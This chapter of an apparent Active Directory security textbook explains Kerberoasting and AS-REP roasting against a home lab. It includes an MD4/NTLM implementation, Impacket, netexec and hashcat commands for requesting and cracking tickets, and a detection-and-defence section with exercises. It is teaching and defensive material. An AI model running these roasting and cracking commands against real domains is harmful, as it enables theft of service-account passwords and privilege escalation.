# Chapter 13: Attacking Kerberos


Kerberos is the more secure of AD's two authentication protocols, yet it has two well-known weaknesses that follow directly from how it works (Section 11.4), and both let an attacker turn a single ordinary credential into crackable material for privileged accounts, entirely offline. They are **Kerberoasting** and **AS-REP roasting**. This chapter shows both against the lab, and — because the library insists the cryptography be real, not asserted — computes the hash that both ultimately attack.

## 13.1 The hash underneath it all: NTLM

Both attacks end in cracking a hash, and for RC4-based Kerberos that hash is the account's **NT hash**: the MD4 of the password encoded as UTF-16LE. It is worth building once, because the same hash underpins NTLM authentication (Chapter 14), pass-the-hash (Chapter 15) and RC4 Kerberos tickets. Here it is from scratch — a pure-Python MD4 — checked against the standard empty-password value every Windows admin has seen:

```python
import struct
def md4(msg: bytes) -> bytes:
    def lrot(x,n): x&=0xFFFFFFFF; return ((x<<n)|(x>>(32-n)))&0xFFFFFFFF
    A,B,C,D=0x67452301,0xefcdab89,0x98badcfe,0x10325476
    ml=len(msg)*8; msg+=b'\x80'
    while len(msg)%64!=56: msg+=b'\x00'
    msg+=struct.pack('<Q',ml)
    for off in range(0,len(msg),64):
        X=list(struct.unpack('<16I',msg[off:off+64])); a,b,c,d=A,B,C,D
        F=lambda x,y,z:(x&y)|(~x&z); G=lambda x,y,z:(x&y)|(x&z)|(y&z); H=lambda x,y,z:x^y^z
        for i in (0,4,8,12):
            a=lrot(a+F(b,c,d)+X[i],3);   d=lrot(d+F(a,b,c)+X[i+1],7)
            c=lrot(c+F(d,a,b)+X[i+2],11);b=lrot(b+F(c,d,a)+X[i+3],19)
        for i in (0,1,2,3):
            a=lrot(a+G(b,c,d)+X[i]+0x5a827999,3);  d=lrot(d+G(a,b,c)+X[i+4]+0x5a827999,5)
            c=lrot(c+G(d,a,b)+X[i+8]+0x5a827999,9);b=lrot(b+G(c,d,a)+X[i+12]+0x5a827999,13)
        for i in (0,2,1,3):
            a=lrot(a+H(b,c,d)+X[i]+0x6ed9eba1,3);  d=lrot(d+H(a,b,c)+X[i+8]+0x6ed9eba1,9)
            c=lrot(c+H(d,a,b)+X[i+4]+0x6ed9eba1,11);b=lrot(b+H(c,d,a)+X[i+12]+0x6ed9eba1,15)
        A=(A+a)&0xFFFFFFFF;B=(B+b)&0xFFFFFFFF;C=(C+c)&0xFFFFFFFF;D=(D+d)&0xFFFFFFFF
    return struct.pack('<4I',A,B,C,D)

def ntlm(pw): return md4(pw.encode('utf-16-le'))
print("NTLM('')           =", ntlm('').hex())
print("NTLM('Password123')=", ntlm('Password123').hex())
```

Run output:

```
NTLM('')           = 31d6cfe0d16ae931b73c59d7e0c089c0
NTLM('Password123')= 58a478135a93ac3bf058a5ea0e8fdb71
```

The empty-password value `31d6…089c0` is the one you see on accounts with blank passwords, and it is a useful sanity check that the implementation is correct. The key fact for this chapter: for the legacy **RC4-HMAC** Kerberos encryption type (etype 23), **the ticket-encryption key *is* this NT hash**. So cracking an RC4 Kerberos ticket is, under the hood, guessing a password, hashing it with MD4, and testing whether it decrypts the ticket.

## 13.2 Kerberoasting

Recall from Section 11.4 that a service ticket (TGS) is encrypted with the *service account's* key, and from Section 11.5 that **any authenticated user can request a service ticket for any SPN**. Put them together: an attacker with any domain credential asks the KDC for a service ticket for a service account's SPN, receives a ticket encrypted with that account's key, and cracks it offline to recover the service account's password. Service accounts are prime targets because they often have weak, rarely-changed passwords and strong privileges.

The attack against the lab's `svc_sql` (which you gave an SPN in Chapter 2):

```
kali> GetUserSPNs.py lab.local/bob:'Summer2026!' -dc-ip 10.10.0.10 -request
# or with netexec:
kali> netexec ldap 10.10.0.10 -u bob -p 'Summer2026!' --kerberoasting roast.txt
```

**not run** (no domain here). This returns a `$krb5tgs$` hash. You then crack it offline:

```
kali> hashcat -m 13100 roast.txt rockyou.txt
```

**not run.** Hashcat mode **13100** is Kerberoasting (RC4-HMAC TGS). Under the hood, for each candidate password it derives the RC4 key as `NTLM(candidate)` — exactly the function above — and tests whether it decrypts the ticket's encrypted part into the expected structure. In the lab, you can prove the relationship directly:

```python
key = ntlm('Summer2026!')          # svc_sql's password, in your lab
print("svc_sql RC4 Kerberos key =", key.hex())
# -> 41aed72cec76816423703d8e545eea31  (run output)
```

That is the actual key the KDC uses to encrypt `svc_sql`'s service tickets, derived from nothing but the password. Crack the password and you own the service account — and whatever it can reach.

**Why RC4 and not AES.** Modern AD can issue AES-encrypted tickets (etypes 17/18), which use a slower PBKDF2-based key derivation and are much harder to crack. Attackers therefore often *request* RC4 explicitly, and defenders should disable RC4 where possible (Section 13.5). If a ticket comes back as AES (`$krb5tgs$18$`), cracking is far slower — another reason strong service-account passwords matter.

## 13.3 AS-REP roasting

The second Kerberos attack targets accounts configured with **"Do not require Kerberos pre-authentication"** (you set this on `bob` in Chapter 2 to practise). Normally the AS-REQ includes pre-authentication data encrypted with the user's key, proving they know the password before the KDC responds. For an account without pre-auth required, the KDC will return an AS-REP — part of it encrypted with the user's key — to *anyone who asks*, with no proof at all. That encrypted part is crackable offline, exactly like a Kerberoast hash.

```
kali> GetNPUsers.py lab.local/ -usersfile users.txt -dc-ip 10.10.0.10 -no-pass
kali> GetNPUsers.py lab.local/bob -dc-ip 10.10.0.10 -no-pass      # if you know bob is pre-auth-disabled
```

**not run.** This returns a `$krb5asrep$` hash, cracked with:

```
kali> hashcat -m 18200 asrep.txt rockyou.txt       # 18200 = AS-REP roast
```

**not run.** The beauty of AS-REP roasting for an attacker is that it needs **no credential at all** — just a username that has pre-auth disabled. That is why it is often the very first thing tried against a domain where the attacker has a list of usernames but no password yet.

## 13.4 Why these attacks work, in one sentence

Both attacks exploit the same structural fact: Kerberos hands out, to relatively unprivileged requesters, material encrypted with a target account's password-derived key, and that material can be tested against password guesses offline forever. The cryptography is sound; the exposure is architectural. That is why the defences are about *keys and privileges*, not about patching a bug.

## Detect and defend

**Detect.** Kerberoasting shows as a burst of **TGS-REQ** requests, especially requests specifying **RC4** (etype 23) when the domain otherwise uses AES — Windows **Event ID 4769** (a Kerberos service ticket was requested) with encryption type `0x17` is the classic signal. A single account requesting tickets for many SPNs at once is a strong indicator. AS-REP roasting shows as **Event ID 4768** (TGT requested) with pre-authentication not used. Microsoft Defender for Identity flags both.

**Defend.**

- **Strong, long service-account passwords** (25+ characters) so offline cracking fails even if the ticket is captured. Better, use **Group Managed Service Accounts (gMSAs)**, whose 120-character passwords AD manages and rotates automatically — effectively uncrackable.
- **Disable RC4** for Kerberos where possible, forcing AES, which is far slower to crack.
- **Require pre-authentication** on every account — audit for and remove "do not require pre-authentication" (it should essentially never be set).
- **Minimise SPNs on user accounts** and the privileges of the accounts that must have them; a Kerberoastable account that is not privileged is a much smaller prize.
- **Alert on 4769 with RC4 and on 4768 without pre-auth**, and plant a honeytoken SPN account that nothing legitimate ever requests.

## Exercises

1. Run the Section 13.1 code and confirm `NTLM('')` is `31d6…089c0`. Then compute the NT hash of your lab `svc_sql` password and confirm it matches what `secretsdump` or `hashcat` treats as the key.
2. Kerberoast `svc_sql` from `bob`'s credential and crack the ticket with a wordlist that contains the password. Then change `svc_sql`'s password to a 25-character random string and confirm the same wordlist fails.
3. AS-REP roast `bob` (which you set pre-auth-disabled) with `GetNPUsers.py` and `-no-pass`. Why does this attack need no valid credential?
4. On `dc01`, turn on auditing and perform a Kerberoast; find the Event ID 4769 entries with RC4 encryption. How would you distinguish this from normal ticket requests?

## Solutions

1. The empty-password hash prints `31d6cfe0d16ae931b73c59d7e0c089c0`. Your `svc_sql` password hashed with the same `ntlm()` function equals the RC4 Kerberos key for that account, which is exactly what the cracker is guessing against — demonstrating that Kerberoasting an RC4 ticket is password-guessing with MD4.
2. With a wordlist containing the password, hashcat mode 13100 recovers it in moments. After changing to a 25-character random password, the wordlist (and any realistic brute force) fails, because the keyspace is far too large — the whole defence for service accounts in one experiment.
3. AS-REP roasting needs only a username that has pre-authentication disabled, because such an account causes the KDC to return encrypted material to an unauthenticated requester. No password is proven before the KDC responds, so the attacker never needs a credential — just the name.
4. Kerberoasting produces many 4769 events from one account in a short window, frequently with encryption type `0x17` (RC4) even though normal modern traffic uses AES (`0x12`). The combination — one principal, many SPNs, RC4 — is what separates it from the steady trickle of legitimate per-service ticket requests.
